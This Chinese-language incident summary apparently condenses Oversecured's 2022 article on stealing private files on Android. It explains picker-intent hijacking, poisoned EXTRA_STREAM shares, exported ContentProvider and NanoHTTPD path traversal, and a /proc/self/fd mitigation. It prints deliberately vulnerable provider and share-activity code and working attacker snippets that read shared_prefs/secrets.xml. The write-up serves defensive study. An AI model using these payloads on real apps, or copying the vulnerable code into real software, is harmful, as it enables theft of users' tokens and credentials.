# [事件] Android分享组件文件流与导出ContentProvider任意私有文件窃取（Oversecured）

* **攻击类型**：高危权限诱导 · Android 跨应用文件与 URI 边界绕过（隐式 Intent 劫持、`ACTION_SEND`/`EXTRA_STREAM` 分享组件滥用、导出 `ContentProvider` 路径遍历、`FileProvider` 宽路径暴露、`grantUriPermissions` 越权及本地 Web 服务目录穿越）
* **活跃时间与地区**：2022-05-20 公开披露 · 全球 Android 生态 · 原文统计分析显示超过 90% 的受测应用存在不同严重程度的 ContentProvider 实现错误；点名在 Google、TikTok、Amazon 应用及三星（Samsung）预装系统应用中发现相关漏洞实例
* **涉事软件与样本**：受影响或被点名案例：Google、TikTok、Amazon 应用、Samsung 预装系统应用，以及 Oversecured 官方靶场样本 OVAA（Oversecured Vulnerable Android App）；演示包名与组件：`com.victim`、`com.victim.ShareActivity`、`com.victim.MyContentProvider`（authority `com.victim.myprovider`）、攻击侧组件 `.PickerActivity`；涉及敏感路径 `/data/user/0/{package_name}`（如 `/data/user/0/com.victim/shared_prefs/secrets.xml`）与公共中转路径 `/storage/emulated/0/Android/data/{package_name}`（`getExternalCacheDir()`）；本地 HTTP 库 `NanoHTTPD`（默认示例端口 `8080`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：目标应用发起常规文件选择或暴露文件接收入口

* **行为序列与强迫交互**：
  1. 在 Android 安全模型中，应用私有目录 `/data/user/0/{package_name}` 仅宿主自身与 `root` 等系统用户可访问，常用于存放 Token 与用户凭据；而 `/storage/emulated/0`（`/sdcard`）及 `/storage/emulated/0/Android/data/{package_name}`（即使在 SDK 29+ 引入目录限制后仍应视为公共区域）可被同机其他应用读取。
  2. 受害应用在常规业务流程中（如聊天附件发送、头像更换等）通过隐式 Intent（`ACTION_GET_CONTENT`、`IMAGE_CAPTURE`、`VIDEO_CAPTURE`、`ACTION_PICK`、`com.android.camera.action.CROP`）拉起外部选择器，或在 `AndroidManifest.xml` 中导出 `ShareActivity` 接收外部 `ACTION_SEND` / `ACTION_SEND_MULTIPLE` 的 `Intent.EXTRA_STREAM`，或导出 `ContentProvider` / 开启内置 `NanoHTTPD` 本地服务器。
* **真实诱骗原话 / 界面文案**：原文为 Oversecured 安全核查与漏洞利用技术文章，未披露具体诱骗界面文字或话术。

#### 阶段 2：同机恶意应用劫持选择器或直接投递恶意 URI

* **行为序列与强迫交互**：
  1. **路径 A（隐式 Intent 劫持）**：同机恶意应用在 Manifest 中注册高优先级（`android:priority="999"`）导出组件 `.PickerActivity`，拦截 `android.intent.action.PICK`（匹配 `image/*` 与 `*/*`）。用户触发选择动作时，恶意 `.PickerActivity` 提前调用 `StrictMode.setVmPolicy(StrictMode.VmPolicy.LAX)` 绕过 `targetSdkVersion >= 18` 的 `FileUriExposedException` 本地检测，并通过 `setResult(-1, new Intent().setData(uri))` 返回指向受害应用自身私有目录的 `file:///data/user/0/com.victim/shared_prefs/secrets.xml` 或指向受害应用内部未导出 `FileProvider`（配置了 `root-path`、宽泛 `files-path="."` 或 `cache-path`）的 `content://` URI（因访问发生在受害应用自身上下文内，Android 不拦截其读取自身非导出 Provider）。
  2. **路径 B（分享组件 `EXTRA_STREAM` 投毒）**：攻击者直接显式构造 `ACTION_SEND` Intent 指向 `com.victim.ShareActivity`，先设 `StrictMode.VmPolicy.LAX`，再将 `Intent.EXTRA_STREAM` 设为 `file:///data/user/0/com.victim/shared_prefs/secrets.xml` 并调用 `startActivity()`。
  3. **路径 C（导出 `ContentProvider` 路径遍历与权限重定向）**：攻击者直接向弱权限或无权限保护的导出 `ContentProvider` 发起 `openInputStream()` 查询，传入带遍历序列的 `content://com.victim.myprovider/../../shared_prefs/secrets.xml`（或利用 `Uri.getLastPathSegment()` 自动将 `%2F` 解码为 `/` 绕过校验）；或诱使存在缺陷的应用回传带有自定义 `Data`/`ClipData` 及 `FLAG_GRANT_READ_URI_PERMISSION` / `FLAG_GRANT_WRITE_URI_PERMISSION` 的 Intent，获取对内部带 `android:grantUriPermissions="true"` Provider 的任意访问权。
  4. **路径 D（WebView 与本地 Web 服务器）**：攻击者还可利用 WebView 中的不安全 `WebResourceResponse` 实现（曾在 Amazon 应用中发现）、开启通用/文件 URL 访问时的 XHR 查询、被劫持的 WebView 文件选择器，或向应用内运行在本地网络 `8080` 端口的 `NanoHTTPD` 服务发送 `/cache/../../...` 路径穿越 HTTP 请求。
* **真实诱骗原话 / 界面文案**：原文为技术分析文章，未披露具体诱骗界面文字或话术。

#### 阶段 3：宿主应用以自身高权限打开并转存私有文件

* **行为序列与强迫交互**：
  1. 在隐式 Intent 与分享组件场景中，受害应用在 `onActivityResult()` 或 `ShareActivity.onCreate()` 接收到攻击者控制或伪造的 `Uri` 后，直接调用 `getContentResolver().openInputStream(uri)` 打开该资源（该方法同时支持 `file://` 与 `content://` 协议）。
  2. 受害应用以自身沙箱权限将私有文件（如 `secrets.xml`）逐字节复制到公共缓存目录 `getExternalCacheDir()` 下的 `"temp"` 文件，或在聊天/分享流程中直接将其作为附件发出。
  3. 在导出 `ContentProvider` 场景中，`MyContentProvider.openFile()` 未做规范化目录前缀校验，直接通过 `new File(root, uri.getPath())` 或 `Uri.getLastPathSegment()` 拼接路径并返回 `ParcelFileDescriptor.open(file, MODE_READ_ONLY)`，相当于直接将任意私有文件描述符交还给零存储权限的调用方。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面话术。

#### 阶段 4：跨应用读取凭据与私有数据失窃

* **行为序列与强迫交互**：
  1. 攻击者应用无需获取额外系统权限，即可直接读取受害应用转存至公共存储 `/storage/emulated/0/Android/data/{package_name}` 的缓存副本，或直接从 `openInputStream()` 返回的文件描述符以及 `NanoHTTPD` HTTP 响应体中读出 `shared_prefs/secrets.xml` 等内部令牌与用户敏感数据。
  2. 同设备下具有相同 `android:sharedUserId` 的应用也可借此横向利用并互相读取私有文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面话术。

---

### 真实样本静态逆向与代码对抗特征

Oversecured 报告与 OVAA 靶场披露的漏洞代码、攻击载荷及修复校验实现如下：

* **漏洞侧（`ShareActivity` 接收外部 `EXTRA_STREAM` 并转存公共缓存）**：
```xml
<activity
    android:name=".ShareActivity"
    android:enabled="true"
    android:exported="true">
    <intent-filter>
        <action android:name="android.intent.action.SEND" />
        <action android:name="android.intent.action.SEND_MULTIPLE" />
        <category android:name="android.intent.category.DEFAULT" />
        <data android:mimeType="image/*" />
        <data android:mimeType="*/*" />
    </intent-filter>
</activity>
```
```java
public class ShareActivity extends Activity {
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Intent intent = getIntent();
        String action = intent.getAction();
        if (Intent.ACTION_SEND.equals(action)) {
            Uri uri = intent.getParcelableExtra(Intent.EXTRA_STREAM);
            processUri(uri);
        } else if (Intent.ACTION_SEND_MULTIPLE.equals(action)) {
            List<Uri> uris = intent.getParcelableArrayListExtra(Intent.EXTRA_STREAM);
            processUris(uris);
        }
    }

    private void processUri(Uri uri) {
        File cacheFile = new File(getExternalCacheDir(), "temp");
        copy(uri, cacheFile);
    }
}
```

* **攻击侧（`PickerActivity` 劫持隐式 Intent 与直接投递私有 `file://` URI）**：
```xml
<activity
    android:name=".PickerActivity"
    android:enabled="true"
    android:exported="true">
    <intent-filter android:priority="999">
        <action android:name="android.intent.action.PICK" />
        <category android:name="android.intent.category.DEFAULT" />
        <data android:mimeType="image/*" />
        <data android:mimeType="*/*" />
    </intent-filter>
</activity>
```
```java
// 1. 绕过 FileUriExposedException 并通过隐式 PICK 返回宿主私有文件路径
StrictMode.setVmPolicy(StrictMode.VmPolicy.LAX);
Uri uri = Uri.parse("file:///data/user/0/com.victim/shared_prefs/secrets.xml");
setResult(-1, new Intent().setData(uri));
finish();

// 2. 直接向目标 ShareActivity 投递私有文件路径
StrictMode.setVmPolicy(StrictMode.VmPolicy.LAX);
Intent intent = new Intent(Intent.ACTION_SEND);
intent.setClassName("com.victim", "com.victim.ShareActivity");
intent.putExtra(Intent.EXTRA_STREAM,
    Uri.parse("file:///data/user/0/com.victim/shared_prefs/secrets.xml"));
startActivity(intent);
```

* **漏洞侧与攻击侧（导出 `ContentProvider` 路径遍历与 `openFile()` 越权读取）**：
```xml
<provider
    android:name=".MyContentProvider"
    android:authorities="com.victim.myprovider"
    android:exported="true" />
```
```java
// 漏洞实现：直接拼接 uri.getPath()
public ParcelFileDescriptor openFile(Uri uri, String mode) throws FileNotFoundException {
    File root = new File(getContext().getFilesDir(), "my_files");
    File file = new File(root, uri.getPath());
    return ParcelFileDescriptor.open(file, ParcelFileDescriptor.MODE_READ_ONLY);
}

// 攻击侧直接读取
Uri uri = Uri.parse("content://com.victim.myprovider/../../shared_prefs/secrets.xml");
try (InputStream inputStream = getContentResolver().openInputStream(uri)) {
    Log.d("evil", IOUtils.toString(inputStream));
}
```

* **本地 HTTP 服务器路径遍历（`NanoHTTPD` 监听 8080 端口）**：
```java
if (requestUri.startsWith("/cache/")) {
    String path = requestUri.substring("/cache/".length());
    File requestedFile = new File(context.getCacheDir(), path);
    ...
    InputStream inputStream = new FileInputStream(requestedFile);
    return newFixedLengthResponse(Response.Status.OK, mimeType, inputStream, requestedFile.length());
}
```

* **官方推荐的 `/proc/self/fd/` 符号链接校验拦截（阻止外部 URI 指向应用内部 `dataDir`）**：
```java
private static boolean isInternalUri(Context context, Uri uri) throws IOException {
    ParcelFileDescriptor fd = context.getContentResolver().openFileDescriptor(uri, "r");
    return isInternalFile(context, fd);
}

private static boolean isInternalFile(Context context, ParcelFileDescriptor fileDescriptor) throws IOException {
    int fd = fileDescriptor.getFd();
    Path fdPath = Paths.get("/proc/self/fd/" + fd);
    Path filePath = Files.readSymbolicLink(fdPath);
    Path internalPath = Paths.get(context.getApplicationInfo().dataDir);
    return filePath.startsWith(internalPath);
}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Oversecured (2022-05-20) — Android Security Checklist: Theft of Arbitrary Files](https://oversecured.com/blog/android-security-checklist-theft-of-arbitrary-files)
